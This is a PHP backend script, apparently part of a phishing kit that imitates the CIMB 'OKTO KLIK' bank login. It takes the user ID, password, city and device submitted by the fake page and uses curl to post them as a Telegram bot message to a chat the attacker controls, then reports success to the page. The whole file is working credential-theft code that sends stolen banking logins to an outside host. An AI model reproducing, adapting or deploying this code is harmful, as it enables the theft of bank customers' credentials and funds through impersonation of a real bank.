<?php 
header('Content-Type: text/html; charset=utf-8');
mb_internal_encoding('UTF-8');
mb_http_output('UTF-8');
session_start();

// Include file send.php yang berisi konfigurasi bot Telegram
include "./send.php";

// Set header agar menerima JSON
header('Content-Type: application/json');

// Ambil input JSON dari body
$input = json_decode(file_get_contents('php://input'), true);

// Cek apakah data ada
if (!$input) {
    http_response_code(400);
    echo json_encode(['status' => 'error', 'message' => 'Data tidak valid.']);
    exit;
}

// Ambil variabel dari input
$username = htmlspecialchars($input['username'] ?? '');
$password = htmlspecialchars($input['password'] ?? '');
$city = htmlspecialchars($input['kota'] ?? ''); 
$device = htmlspecialchars($input['perangkat'] ?? ''); // Perbaikan: perhatikan nama field dari JS adalah 'perangkat'

// Format pesan ke Telegram dengan format Markdown untuk teks tebal
$message = "*CIMB OKTO KLIK*

*UserID* : $username
*Password* : $password

*Kota* : $city 
*Device* : $device";

// Kirim ke Telegram dengan parse_mode Markdown
$send = [
    'chat_id' => $telegram_id,
    'text' => $message,
    'parse_mode' => 'Markdown' // Tambahkan parse mode untuk formatting
];

$ch = curl_init("https://api.telegram.org/bot{$id_bot}/sendMessage");
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_setopt($ch, CURLOPT_POSTFIELDS, $send);
$result = curl_exec($ch);
curl_close($ch);

// Respon balik ke JavaScript
echo json_encode(['status' => 'success']); 
?>